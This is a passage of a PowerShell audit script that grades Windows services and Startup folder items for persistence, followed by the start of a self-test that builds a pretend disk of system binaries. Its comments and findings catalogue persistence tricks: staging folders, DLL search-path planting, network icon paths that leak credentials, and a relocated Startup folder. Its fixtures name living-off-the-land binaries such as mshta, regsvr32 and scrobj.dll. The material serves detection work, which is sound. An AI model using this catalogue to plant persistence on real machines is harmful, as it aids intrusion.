            if ($f2.Length -eq 0) { $f2 = [string]$x.File }
            $x = @{ Sev = $sv2; Tier = 'raised'; File = $f2; Line = ("[$sv2] " + ([string]$x.Line -creplace '^\[[A-Z]+\] ', '') + " It also names two different ServiceDlls (under Parameters: $(Get-CleanText ([string]$e.Dll)); on the service key: $(Get-CleanText ([string]$e.DllKey))): which one its host loads is not measured -- read both (T1543.003)." + $more) }
        }
        # A program inside an MSIX package that only an administrator can
        # look up (the live reader marks it Defer): on a standard-user token
        # the token explains the gap, so it is a counted deferral, never a
        # row -- but only when the line is that program, quoted or alone,
        # handed nothing but plain switches: what it is handed is graded
        # whoever signed it. A staging path or any CRITICAL is never deferred.
        if (-not $Elevated -and -not $twoDll -and ([string]$imgCut.Hidden).Length -eq 0 -and [string]$x.Sev -eq 'WARNING' -and ([string]$x.File).Length -gt 0 -and [string]$x.Line -cmatch ', and its signature could not be verified \(') {
            $ff = Get-FileFacts ([string]$x.File) $Probe $DriveKind
            if ($ff.Defer -eq $true -and (Test-Same ([string]$ff.State) 'unverified')) {
                $xr = $raw.Trim(' ', "`t")
                $fpf = Get-AsciiFold (Get-NormalWinPath ([string]$x.File))
                $rest = $null
                if (Test-Starts $xr '"') {
                    $q = Get-IndexOf $xr.Substring(1) '"'
                    if ($q -ge 0 -and (Test-Same (Get-AsciiFold (Get-NormalWinPath $xr.Substring(1, $q))) $fpf)) { $rest = $xr.Substring($q + 2) }
                } elseif (Test-Same (Get-AsciiFold (Get-NormalWinPath $xr)) $fpf) { $rest = '' }
                if ($null -ne $rest -and (Get-NonPlainSwitch $rest).Length -eq 0) { $pkgDeferred.Add($name); $n--; continue }
            }
        }
        $lines.Add($x.Line)
        if ($x.Sev -ne 'OK') { $sev = Get-MaxSev $sev $x.Sev; $hits.Add(@{ Name = [string]$e.Name; File = [string]$x.File }) }
        else { $tiers[[string]$x.Tier] = [int]$tiers[[string]$x.Tier] + 1 }
    }
    if (-not $pathSafe -and $pathWhy.Length -gt 0) { $lines.Add("[INFO] Services: the machine's search path holds a folder a standard user may be able to write to ($(Get-CleanText $pathWhy)), so a Windows program this check has no record of as a service is named rather than listed -- one that loads a DLL from the search path would load what is placed there.") }
    elseif (-not $pathSafe) { $lines.Add("[INFO] Services: the machine's search path could not be read, so a Windows program this check has no record of as a service is named rather than listed -- whether one that loads a DLL from the search path would load one a standard user placed is not known.") }
    if ($deferred -gt 0) { $lines.Add("[DEFERRED - ADMIN REQUIRED] Services: $deferred service key(s) could not be read from this standard-user token; an audit run as administrator reads them.") }
    if ($pkgDeferred.Count -gt 0) {
        $deferred += $pkgDeferred.Count
        $lines.Add("[DEFERRED - ADMIN REQUIRED] Services: $($pkgDeferred.Count) service(s) run a program inside an MSIX package that this standard-user token cannot look up ($((@($pkgDeferred.ToArray()) | Select-Object -First 8) -join ', ')); an audit run as administrator reads the package's signature.")
    }
    $cp = Get-CodePointNote @($lines.ToArray())
    if ($cp.Length -gt 0) { $lines.Add($cp) }
    $counted = "$drivers driver(s) left to the driver audit, $inst per-user instance(s) graded under their template, $noType key(s) holding no service"
    $counted = $counted + "; $fcN failure command(s) graded, $($fcTiers.known) of them Windows' own text that no failure action runs, $($fcTiers.listed) listed"
    if ($sev -eq 'OK' -and $gap -eq 'OK') {
        if ($n -eq 0) { $lines.Add("[INFO] Services: no service was found to grade ($counted).") }
        else { $lines.Add("[OK] Services: $n service(s) graded, none raised -- $($tiers.known) known to a clean Windows, $($tiers.listed) listed and not cleared (the [INFO] lines above); $counted.") }
    } else { $lines.Add("[INFO] Services: $n service(s) graded; $counted.") }
    return @{ Lines = @($lines.ToArray()); Sev = $sev; Gap = $gap; Deferred = $deferred; Hits = @($hits.ToArray()) }
}

# PURE. %XX in a file: address, decoded the way the shell decodes it before
# it opens the file (%5C is a backslash, %63 a c): a staging folder spelled
# that way is still a staging folder.
function Get-PercentDecoded {
    param([string]$Text)
    $hex = '0123456789abcdef'
    $sb = New-Object System.Collections.Generic.List[string]
    $i = 0
    while ($i -lt $Text.Length) {
        $c = $Text.Substring($i, 1)
        if ((Test-Same $c '%') -and ($i + 2) -lt $Text.Length) {
            $hi = Get-IndexOf $hex (Get-AsciiFold $Text.Substring($i + 1, 1))
            $lo = Get-IndexOf $hex (Get-AsciiFold $Text.Substring($i + 2, 1))
            if ($hi -ge 0 -and $lo -ge 0) { $sb.Add([string][char]($hi * 16 + $lo)); $i += 3; continue }
        }
        $sb.Add($c); $i++
    }
    return ($sb.ToArray() -join '')
}

# PURE. The Startup folders (-Part Startup). Folders: @( @{ Path; Scope =
# user|common; State = ok|nokey|denied|unreadable|notlocal|reparse; Error;
# Items = @( @{ Name; Kind = lnk|url|file|unreadable; Target; Args; WorkDir;
# Icon; Url; Path; Why; HiddenSystem } ); More (the reader stopped early);
# Shell (the folder's raw User Shell Folders value, '' when there is none) } ). A shortcut is graded as the command it starts; a file
# placed directly in the folder, and an Internet shortcut, are named (the
# owner's rules, 2026-12-12). A folder that could not be read is a raised
# gap -- a counted deferral only when a standard-user token was refused the
# all-users folder, where the token explains it.
function Get-StartupReport {
    param([object[]]$Folders, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which, [string]$SystemRoot = $env:SystemRoot,
          [string]$SystemDrive = '', [string]$ProfileRoot = '', [bool]$Elevated = $true)
    $lines = New-Object System.Collections.Generic.List[string]
    $sev = 'OK'; $gap = 'OK'; $deferred = 0; $n = 0; $listed = 0
    $hits = New-Object System.Collections.Generic.List[object]
    foreach ($fo in @($Folders)) {
        $fp = Get-CleanText ([string]$fo.Path)
        $common = Test-Same ([string]$fo.Scope) 'common'
        $st = [string]$fo.State
        if (Test-Same $st 'nokey') { continue }
        if (-not (Test-Same $st 'ok')) {
            if ((Test-Same $st 'denied') -and $common -and -not $Elevated) {
                $lines.Add("[DEFERRED - ADMIN REQUIRED] Startup folders: $fp could not be read from this standard-user token; an audit run as administrator reads it.")
                $deferred++; continue
            }
            $why = Get-CleanText ([string]$fo.Error)
            if (Test-Same $st 'notlocal') { $why = 'it is not on a local fixed drive (a redirected folder), so this audit did not open it' }
            if (Test-Same $st 'reparse') { $why = 'it is reached through a link, which this audit does not follow' }
            $lines.Add("[WARNING] Startup folder check NOT performed -- $fp could not be read ($why), so a program started at sign-in from there would go unseen (T1547.001).")
            $gap = 'WARNING'; continue
        }
        $tail = "at this account's sign-in"
        if ($common) { $tail = "at every user's sign-in" }
        # Where Windows is told to keep the folder (User Shell Folders): moving
        # it is a way to run things at sign-in from a folder nobody looks in.
        $shv = [string]$fo.Shell
        if ($shv.Length -gt 0) {
            # Compared as a path, as Windows reads it: the variables filled
            # in, case folded, a trailing backslash dropped -- so the default
            # folder written out in full is still the default.
            $shf = (Get-AsciiFold (Get-NormalWinPath (Expand-StubText $shv.Trim('"')))).TrimEnd('\')
            # (Written in Windows' own case: a variable's name is filled in
            # before anything is folded.)
            $defaults = @('%USERPROFILE%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup', '%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup')
            if ($common) { $defaults = @('%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup', '%ALLUSERSPROFILE%\Microsoft\Windows\Start Menu\Programs\Startup') }
            $defPaths = @(foreach ($dv in $defaults) { (Get-AsciiFold (Get-NormalWinPath (Expand-StubText $dv))).TrimEnd('\') })
            if (-not (Test-InList $shf $defPaths)) {
                $lines.Add("[WARNING] Startup folder for $(if ($common) { 'all users' } else { 'this account' }) is set to $(Get-CleanText $shv) (Explorer\User Shell Folders), not where Windows keeps it: anything placed there runs $tail -- check that you or your IT moved it (T1547.001).")
                $sev = Get-MaxSev $sev 'WARNING'
            }
        }
        $seen = 0
        foreach ($it in @($fo.Items)) {
            # An item's name is chosen by whoever placed it: one line, plain
            # ASCII, no apostrophe to end the quoted label early.
            $name = (Get-CleanText ([string]$it.Name)).Replace("'", '')
            # desktop.ini is the folder's own metadata only by its exact name
            # AND hidden and system, as Windows writes it; any other is graded.
            if ((Test-Same (Get-AsciiFold ([string]$it.Name)) 'desktop.ini') -and [bool]$it.HiddenSystem) { continue }
            $seen++
            if ($seen -gt $script:MaxEntries) { continue }
            $n++
            if ($name.Length -gt 120) { $name = $name.Substring(0, 120) + '...' }
            $label = "Startup item '$name' in $fp"
            $kind = [string]$it.Kind
            $x = $null; $fault = ''
            $src = @{ Label = $label; Tail = $tail; Tech = '(T1547.001)'; None = 'no Startup item'; Use = 'Startup use'; OnRecord = 'a clean Windows'
                      Known = @(); PerUserOk = (-not $common); MsListed = $true; ProfileRoot = $ProfileRoot; SwitchesOnly = $true }
            try {
                if (Test-Same $kind 'lnk') {
                    $tg = ([string]$it.Target).Trim(' ', "`t")
                    if ($tg.Length -eq 0) {
                        $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label is a shortcut whose target this check could not read (an installer's advertised shortcut, or a shell item), so what it starts $tail is not known -- read it by hand (T1547.001)." }
                    } else {
                        $cmd = '"' + $tg + '"'
                        $ar = ([string]$it.Args).Trim(' ', "`t")
                        if ($ar.Length -gt 0) { $cmd = $cmd + ' ' + $ar }
                        $tgf = Get-AsciiFold (Get-NormalWinPath $tg)
                        $vars = New-Object System.Collections.Generic.List[string]
                        foreach ($vm in [regex]::Matches((Get-AsciiFold $cmd), '%([^%\r\n]+)%')) { $vars.Add([string]$vm.Groups[1].Value) }
                        $oddVar = ''
                        foreach ($vn in $vars) { if ($oddVar.Length -eq 0 -and -not (Test-InList $vn $script:RunKnownVars)) { $oddVar = $vn } }
                        $inFolder = Test-Starts $tgf ((Get-AsciiFold (Get-NormalWinPath ([string]$fo.Path))).TrimEnd('\') + '\')
                        # Graded first: a CRITICAL (attack-shaped content, a
                        # staging folder) stands whatever else is found; the
                        # rules below only raise what would be listed, so an
                        # unset %variable% added to an attack cannot lower it.
                        $g = Get-StubGrade -Component $name -Stub $cmd -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Source $src
                        if ($g -is [hashtable] -and (Test-Same ([string]$g.Sev) 'CRITICAL')) {
                            $x = $g
                        } elseif (Test-Starts $tgf ((Get-AsciiFold $SystemRoot).TrimEnd('\') + '\installer\')) {
                            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label is an installer's advertised shortcut ($(Get-CleanText $tg)): what it starts $tail is decided by Windows Installer, not written in the shortcut -- read it by hand (T1547.001)." }
                        } elseif ($oddVar.Length -gt 0) {
                            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names %$(Get-CleanText $oddVar)%, which is not a variable Windows sets for every account, so this check does not fill it in -- read it by hand: $(Get-CleanText $cmd) (T1547.001)." }
                        } elseif ($inFolder) {
                            $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = $tg; Line = "[WARNING] $label starts $(Get-CleanText $tg), a program kept inside the Startup folder itself, $tail -- installers keep their programs elsewhere: read what it is (T1547.001)." }
                        } else {
                            $x = $g
                            # A shortcut is opened through the shell: a target
                            # that is not a program (.msi, .cpl, .scr, .dll, a
                            # document, a folder) runs whatever its file
                            # association runs, which is never graded here --
                            # signed or not (a document is never signed). Only
                            # a plain verdict on a file that is there is
                            # replaced: a script keeps "runs a script file", and
                            # a link, a network or relative path, an unreadable
                            # or missing file keeps the line that says so.
                            $tExt = [regex]::Match($tgf, '\.[^.\\]*\z').Value
                            $plainVerdict = ($x -is [hashtable]) -and ((Test-Same ([string]$x.Sev) 'OK') -or ((([string]$x.File).Length -gt 0) -and ([string]$x.Line -cmatch ', and (it is not validly signed|its signature could not be verified) \(')))
                            if ($plainVerdict -and -not (Test-Ends $tgf '.exe') -and -not (Test-InList $tExt $script:ScriptExt)) {
                                $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = $tg; Line = "[WARNING] $label opens $(Get-CleanText $tg) $tail, which is not a program: Windows opens it through its file association, which this check does not grade -- read what it is (T1547.001)." }
                            }
                            # Its working folder is on the program's search
                            # path for the files it loads: read as Windows reads
                            # it (quotes off, the variables Windows sets filled
                            # in; one it does not set is not an administrator's
                            # folder).
                            $wd = ([string]$it.WorkDir).Trim(' ', "`t").Trim('"')
                            if ($x -is [hashtable] -and $wd.Length -gt 0) {
                                $wdOdd = $false
                                foreach ($vm in [regex]::Matches((Get-AsciiFold $wd), '%([^%\r\n]+)%')) { if (-not (Test-InList ([string]$vm.Groups[1].Value) $script:RunKnownVars)) { $wdOdd = $true } }
                                $wde = Expand-StubText $wd
                                $wdIn = $wde.TrimEnd('\') + '\x'
                                if ((Test-StagingText $wd) -or (Test-StagingText $wdIn)) {
                                    $x = @{ Sev = 'CRITICAL'; Tier = 'raised'; File = $tg; Line = "[CRITICAL] $label starts $(Get-CleanText $tg) $tail in a staging folder ($(Get-CleanText $wd)), where it would load what was placed beside it: $(Get-CleanText $cmd) (T1547.001)" }
                                } elseif ((Test-Same ([string]$x.Sev) 'OK') -and ($wdOdd -or (-not (Test-AdminOnlyPath $wdIn $SystemRoot) -and -not ((-not $common) -and (Test-OwnAppData $wdIn ([string](Get-AsciiFold $ProfileRoot))))))) {
                                    $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = $tg; Line = "[WARNING] $label starts $(Get-CleanText $tg) $tail in $(Get-CleanText $wd), a folder a standard user may be able to write to: a program loads files from its working folder -- read what is there (T1547.001)." }
                                }
                            }
                            # Its icon is fetched whenever the folder is shown.
                            $ic = ([string]$it.Icon).Trim(' ', "`t")
                            if (Test-Starts $ic '"') { $q = Get-IndexOf $ic '"' 1; if ($q -gt 0) { $ic = $ic.Substring(1, $q - 1) } }
                            $icNet = (Test-Starts $ic '\\') -or ((Get-AsciiFold $ic).Contains('%logonserver%')) -or (Test-Starts (Expand-StubText $ic) '\\')
                            if ($x -is [hashtable] -and (Test-Same ([string]$x.Sev) 'OK') -and $icNet) {
                                $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = $tg; Line = "[WARNING] $label takes its icon from a network path ($(Get-CleanText $ic)): Explorer fetches it whenever the folder is shown, offering this account's credentials to that host (T1547.001)." }
                            }
                        }
                    }
                } elseif (Test-Same $kind 'url') {
                    $u = [string]$it.Url
                    $us = Get-CleanText $u
                    if ($us.Length -eq 0) { $us = '(no address)' }
                    $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label is an Internet shortcut: Windows opens its address $tail -- $us -- read where it leads (T1547.001)." }
                    # A file: or network address is a path: graded as one too,
                    # through the same door (a network path is named, never
                    # opened), and a staging folder there is CRITICAL.
                    $uf = Get-AsciiFold $u
                    $pp = ''
                    if (Test-Starts $uf 'file:///') { $pp = Get-PercentDecoded ($u.Substring(8)) }
                    elseif (Test-Starts $uf 'file://') { $pp = '\\' + (Get-PercentDecoded ($u.Substring(7))) }
                    elseif (Test-Starts $uf 'file:') { $pp = Get-PercentDecoded ($u.Substring(5)) }
                    elseif ((Test-Starts $u '\\') -or ($uf -cmatch '^[a-z]:[\\/]')) { $pp = $u }
                    if ($pp.Length -gt 0) {
                        $g = Get-StubGrade -Component $name -Stub ('"' + $pp.Replace('/', '\') + '"') -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Source $src
                        if ($g -is [hashtable] -and (Test-Same ([string]$g.Sev) 'CRITICAL')) {
                            $x = @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $label is an Internet shortcut to a file in a staging folder, or one with attack-shaped content: Windows opens its address $tail -- $us (T1547.001)" }
                        }
                    }
                } elseif (Test-Same $kind 'file') {
                    # Installers place shortcuts in a Startup folder, not
                    # programs: a file placed there is named whatever its
                    # signature (the owner's rule), CRITICAL where a staging
                    # or attack-content rule says so.
                    $ip = [string]$it.Path
                    $g = Get-StubGrade -Component $name -Stub ('"' + $ip + '"') -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Source $src
                    if ($g -is [hashtable] -and (Test-Same ([string]$g.Sev) 'CRITICAL')) { $x = $g }
                    else { $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = $ip; Line = "[WARNING] $label is a program or script placed directly in a Startup folder, so it runs $tail -- installers place shortcuts there, not programs: read what it is (T1547.001)." } }
                } else {
                    $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label could not be read ($(Get-CleanText ([string]$it.Why))), so what it starts $tail is not known -- read it by hand (T1547.001)." }
                }
            } catch { $x = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
            # A fault inside this check must never read as a clean line, or as
            # no line: it is named on the item it happened on.
            if (-not ($x -is [hashtable]) -or ([string]$x.Line).Length -eq 0 -or -not (Test-InList ([string]$x.Sev) @('OK', 'WARNING', 'CRITICAL'))) {
                if ($fault.Length -eq 0) { $fault = 'it gave no verdict' }
                $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label could not be graded -- this check failed on it ($(Get-CleanText $fault)); read it by hand (T1547.001)." }
            }
            $lines.Add($x.Line)
            if ($x.Sev -ne 'OK') { $sev = Get-MaxSev $sev $x.Sev; $hits.Add(@{ Folder = [string]$fo.Path; Name = [string]$it.Name; Item = [string]$it.Path }) }
            else { $listed++ }
        }
        if ($seen -gt $script:MaxEntries -or [bool]$fo.More) {
            $past = 'the items past the first {0}' -f $script:MaxEntries
            if (-not [bool]$fo.More) { $past = '{0} item(s)' -f ($seen - $script:MaxEntries) }
            $lines.Add(("[WARNING] Startup folder check NOT performed for {0} in {1}: only the first {2} were graded, and no Windows keeps that many (T1547.001)." -f $past, $fp, $script:MaxEntries))
            $gap = 'WARNING'
        }
    }
    $cp = Get-CodePointNote @($lines.ToArray())
    if ($cp.Length -gt 0) { $lines.Add($cp) }
    if ($sev -eq 'OK' -and $gap -eq 'OK') {
        if ($n -eq 0) { $lines.Add('[INFO] Startup folders: no item was found.') }
        else { $lines.Add("[OK] Startup folders: $n item(s) graded, none raised -- $listed listed and not cleared (the [INFO] lines above).") }
    }
    return @{ Lines = @($lines.ToArray()); Sev = $sev; Gap = $gap; Deferred = $deferred; Hits = @($hits.ToArray()) }
}

# Whether this token is an administrator's: told by -Elevated (1 or 0), or,
# left at -1, asked of the token. A token that cannot be asked counts as an
# administrator's, so a refused folder is a raised gap, never absorbed as a
# deferral -- a deferral needs the token to be the explanation. The live half
# keeps the answer in $script:tokenElevated. It used a variable named after
# the parameter, which IS the [int]$Elevated parameter (PowerShell names
# ignore case): the -1 became 0, the token was never asked, and an
# administrator's refused folder read as a deferral on every elevated audit
# (tools\lint_ps_traps.ps1 now refuses that shape).
function Get-TokenElevated {
    param([int]$Requested, [scriptblock]$IsAdmin)
    if ($Requested -gt 0) { return $true }
    if ($Requested -eq 0) { return $false }
    try { return [bool](& $IsAdmin) } catch { return $true }
}

if ($SelfTest) {
    $fails = 0
    $script:quiet = $false
    $script:ran = 0
    function T { param([string]$N, [bool]$Ok, [string]$Got)
        $script:ran++
        if ($Ok) { if (-not $script:quiet) { Write-Output "[OK]   $N" } }
        else {
            Write-Output "[FAIL] $(if ($script:quiet) { '(Turkish regional format) ' })$N$(if ($Got) { ": $Got" })"; $script:fails++
            if ($FailFast) { Write-Output '[FAIL] boot_activesetup_check self-test stopped at its first unmet expectation (-FailFast)'; exit 1 }
        }
    }
    # The cases name C:\Windows; %SystemRoot%, %windir% and %APPDATA% in a
    # command are expanded from the environment, which pwsh on Linux lacks.
    # (Windows writes its own Run value as %windir%\system32\....) Restored
    # before leaving.
    $savedSR = $env:SystemRoot; $savedAD = $env:APPDATA; $savedPV = $env:DZ_BAS_LONG; $savedWD = $env:windir
    $savedPU = $env:PUBLIC; $savedPF86 = ${env:ProgramFiles(x86)}; $savedUP = $env:USERPROFILE; $savedPD = $env:ProgramData
    $env:SystemRoot = 'C:\Windows'
    $env:windir = 'C:\Windows'
    # (The Startup cases read a working folder, an icon and a folder's User
    # Shell Folders value with these filled in, as Windows would.)
    $env:PUBLIC = 'C:\Users\Public'; ${env:ProgramFiles(x86)} = 'C:\Program Files (x86)'; $env:USERPROFILE = 'C:\Users\me'; $env:ProgramData = 'C:\ProgramData'
    $env:APPDATA = 'C:\Users\me\AppData\Roaming'
    $env:DZ_BAS_LONG = ('y' * 600)
    $SR = 'C:\Windows'
    $guid = '{11111111-2222-3333-4444-555555555555}'
    $K = [string][char]0x212A; $DOTI = [string][char]0x0130; $SHY = [string][char]0xAD; $ZW = [string][char]0x200B; $NBSP = [string][char]0xA0

    # THE PRETEND DISK. A file exists only if it is listed here; the probe's
    # answer for anything else is "absent". Names are matched by character
    # code with A-Z folded, like the graders do, so a look-alike letter is
    # another file. Every path the graders open, and every name they look up
    # on the search path, is recorded.
    $script:disk = New-Object 'System.Collections.Generic.Dictionary[string,object]' ([StringComparer]::Ordinal)
    $script:onPath = New-Object 'System.Collections.Generic.Dictionary[string,object]' ([StringComparer]::Ordinal)
    $script:opened = New-Object System.Collections.Generic.List[string]
    $script:asked = New-Object System.Collections.Generic.List[string]
    function Add-File {
        param([string]$Path, [string]$Kind = 'ms', [string]$Real = '', [string]$Orig = '*')
        $leaf = (($(if ($Real) { $Real } else { $Path })) -csplit '\\')[-1]
        $f = @{ State = 'signed'; CN = 'Microsoft Windows'; OriginalName = $leaf }
        if ($Kind -eq 'mscorp')     { $f = @{ State = 'signed'; CN = 'Microsoft Corporation'; OriginalName = $leaf } }
        if ($Kind -eq 'mshw')       { $f = @{ State = 'signed'; CN = 'Microsoft Windows Hardware Compatibility Publisher'; OriginalName = $leaf } }
        if ($Kind -eq 'vendor')     { $f = @{ State = 'signed'; CN = 'Example Vendor Ltd'; OriginalName = '' } }
        if ($Kind -eq 'google')     { $f = @{ State = 'signed'; CN = 'Google LLC'; OriginalName = '' } }
        if ($Kind -eq 'gen')        { $f = @{ State = 'signed'; CN = 'Gen Digital Inc.'; OriginalName = '' } }
        if ($Kind -eq 'unsigned')   { $f = @{ State = 'unsigned'; Status = 'NotSigned' } }
        if ($Kind -eq 'data')       { $f = @{ State = 'unsigned'; Status = 'UnknownError' } }
        if ($Kind -eq 'unread')     { $f = @{ State = 'unread'; Why = 'Access to the path is denied.' } }
        if ($Kind -eq 'unverified') { $f = @{ State = 'unverified'; Why = 'The signature service did not answer.' } }
        if ($Kind -eq 'dir')        { $f = @{ State = 'dir' } }
        if ($Kind -eq 'link')       { $f = @{ State = 'reparse'; Link = $Path } }
        if ($Kind -eq 'msixdefer')  { $f = @{ State = 'unverified'; Why = 'its MSIX package cannot be looked up from this standard-user token'; Defer = $true } }
        if ($Real) { $f.RealPath = $Real }
        if ($Orig -cne '*') { $f.OriginalName = $Orig }
        $script:disk[(Get-AsciiFold $Path)] = $f
    }
    function Remove-File { param([string]$Path) [void]$script:disk.Remove((Get-AsciiFold $Path)) }
    # Folders the pretend disk also knows under a short name. Like the real
    # reader, the probe answers with the path as the disk names it -- for a
    # file that is there and for one that is not.
    $script:shortNames = @(@('c:\progra~1', 'C:\Program Files'), @('c:\progra~3', 'C:\ProgramData'), @('c:\users\publik', 'C:\Users\Public'), @('c:\users\victim\downlo~1', 'C:\Users\victim\Downloads'))
    $script:baseProbe = {
        param([string]$p)
        [void]$script:opened.Add($p)
        $k = Get-AsciiFold $p
        $real = ''
        foreach ($sn in $script:shortNames) {
            if ((Test-Starts $k ([string]$sn[0] + '\'))) { $real = [string]$sn[1] + $p.Substring(([string]$sn[0]).Length) }
        }
        if ($script:disk.ContainsKey($k)) {
            $f = $script:disk[$k]
            if ($real.Length -gt 0 -and -not $f.ContainsKey('RealPath')) { $f = $f.Clone(); $f.RealPath = $real }
            return $f
        }
        if ($real.Length -gt 0) { return @{ State = 'absent'; RealPath = $real } }
        return @{ State = 'absent' }
    }
    $dk = { param([string]$l) if ($l -ceq 'C' -or $l -ceq 'c' -or $l -ceq 'D') { 'Fixed' } elseif ($l -ceq 'Z') { 'Network' } elseif ($l -ceq 'E') { 'Removable' } else { 'NoRootDirectory' } }
    # The search path: System32, the Windows folder, then whatever a case put
    # on PATH.
    $which = {
        param([string]$n)
        [void]$script:asked.Add($n)
        foreach ($d in 'C:\Windows\System32', 'C:\Windows') {
            $c = Get-AsciiFold ($d + '\' + $n)
            if ($script:disk.ContainsKey($c) -and $script:disk[$c].State -cne 'dir') { return ($d + '\' + $n) }
        }
        $k = Get-AsciiFold $n
        if ($script:onPath.ContainsKey($k)) { return [string]$script:onPath[$k] }
        return ''
    }
    Add-File 'C:\Windows' 'dir'
    foreach ($n in 'rundll32.exe', 'regsvr32.exe', 'cmd.exe', 'wscript.exe', 'cscript.exe', 'mshta.exe', 'msiexec.exe', 'pcalua.exe',
                   'forfiles.exe', 'conhost.exe', 'notepad.exe', 'ie4uinit.exe', 'unregmp2.exe', 'reg.exe', 'xcopy.exe', 'sdnative.exe',
                   'autochk.exe', 'autofmt.exe', 'poqexec.exe', 'shell32.dll', 'url.dll', 'iesetup.dll', 'mscories.dll', 'themeui.dll', 'advpack.dll',
                   'pcwutl.dll', 'iedkcs32.dll', 'scrobj.dll') { Add-File ('C:\Windows\System32\' + $n) }
    foreach ($n in 'rundll32.exe', 'mscories.dll', 'cmd.exe') { Add-File ('C:\Windows\SysWOW64\' + $n) }
    Add-File 'C:\Windows\SysWOW64\ie4uinit.exe' 'ms' '' ''
    Add-File 'C:\Windows\SysWOW64\iesetup.dll' 'mshw'
    Add-File 'C:\Windows\SysWOW64\iedkcs32.dll' 'ms' '' ''
    # Built-in names as Windows reports them (MEASURED on the runner): with
    # the .MUI of a language file, in another case.
    Add-File 'C:\Windows\System32\rundll32.exe' 'ms' '' 'RUNDLL32.EXE.MUI'
    Add-File 'C:\Windows\System32\ie4uinit.exe' 'ms' '' 'IE4UINIT.EXE.MUI'
    Add-File 'C:\Windows\System32\cmd.exe' 'ms' '' 'Cmd.Exe.MUI'
    Add-File 'C:\Windows\System32\iesetup.dll' 'ms' '' 'iesetup.dll.mui'
    Add-File 'C:\Windows\SysWOW64\unregmp2.exe' 'ms' '' 'pcalua.exe'
    Add-File 'C:\Windows\System32\OpenSSH\ssh.exe'
    Add-File 'C:\Windows\System32\run.cmd' 'data'
    Add-File 'C:\Windows\System32\ie4uinit.com' 'unsigned'
    Add-File 'C:\Windows\System32\noname.exe' 'ms' '' ''
    Add-File 'C:\Windows\System32\hwdriver.dll' 'mshw'
    Add-File 'C:\Windows\Help\unregmp2.exe'
    Add-File 'C:\Windows\Tasks\notepad.exe'
    Add-File 'C:\Program Files\Windows Defender\MpCmdRun.exe' 'mscorp'
    Add-File 'C:\Program Files\Internet Explorer\iexplore.exe' 'mscorp'
    Add-File 'C:\Program Files\OpenSSH\ssh.exe' 'mscorp'
    Add-File 'C:\Program Files\OpenSSH-Vendor\ssh.exe' 'vendor'
    Add-File 'D:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE' 'mscorp'
    Add-File 'C:\Windows\System32\wbem\WMIC.exe'
    Add-File 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    Add-File 'C:\Windows\explorer.exe'
    Add-File 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe'
    Add-File 'C:\Windows\System32\aswBoot.exe' 'gen'
    Add-File 'C:\Windows\System32\agent.exe' 'unsigned'
    Add-File 'C:\Windows\System32\evilnat.exe' 'unsigned'
    Add-File 'C:\Windows\System32\slow.exe' 'unverified'
    Add-File 'C:\Windows\System32\locked.exe' 'unread'
    Add-File 'C:\Program Files\Windows Mail\WinMail.exe'
    Add-File 'C:\Program Files (x86)\Microsoft\Edge\Application\158.0.4370.33\Installer\setup.exe' 'mscorp'
    Add-File 'C:\Program Files (x86)\Microsoft\Edge\Application\9.9.9.9\Installer\setup.exe' 'mscorp' '' 'MpCmdRun.exe'
    Add-File 'C:\Program Files\Acme\Tools\setup.exe' 'mscorp'
    Add-File 'C:\Program Files\Acme\WinMail.exe'
    Add-File 'C:\Program Files\Google\Chrome\Application\158.0.8127.89\Installer\chrmstp.exe' 'google'
    Add-File 'C:\Program Files\Google\Chrome\Application\1.0\Installer\chrmstp.exe' 'google' '' 'GoogleUpdate.exe'
    Add-File 'C:\Program Files\Google\Chrome\Application\9.9\Installer\chrmstp.exe' 'vendor'
    Add-File 'C:\Program Files\Acme\chrmstp.exe' 'google'
    Add-File 'C:\Program Files\Python312\python.exe' 'vendor'
    Add-File 'C:\Program Files\Acme\helperpy.exe' 'vendor' '' 'python.exe'
    Add-File 'C:\Program Files (x86)\AutoIt3\AutoIt3.exe' 'vendor'
    Add-File 'C:\Program Files\Vendor\app.exe' 'vendor'
    Add-File 'C:\Program Files\Vendor\locked.exe' 'unread'
    Add-File 'C:\Program Files\Vendor\slow.exe' 'unverified'
    Add-File 'C:\Program Files\Vendor\signed.msi' 'vendor'
    Add-File 'C:\Program Files\Vendor\signed.dll' 'vendor'
    Add-File 'C:\Program Files\Vendor\iesetup.dll' 'vendor'
    Add-File 'C:\Program Files\Vendor\iedkcs32.dll' 'vendor'
    Add-File 'C:\Program Files\Vendor\shell32.dll' 'vendor'
    Add-File 'C:\Program Files\Vendor\dir.dll' 'dir'
    Add-File 'C:\Program Files\Vendor\locked.dll' 'unread'
    Add-File 'C:\Program Files\Vendor\sub' 'dir'
    Add-File 'C:\Program Files\A  B\x.exe' 'vendor'
    Add-File 'C:\Program Files\Common Files\Acme\cache.dat' 'unsigned'
    Add-File 'C:\Program Files\Acme\ie4uinit.exe'
    Add-File 'C:\Program Files\Acme\helper.exe' 'ms' '' 'Cmd.Exe'
    Add-File 'C:\Program Files\Acme\helper.dll' 'ms' '' 'scrobj.dll'
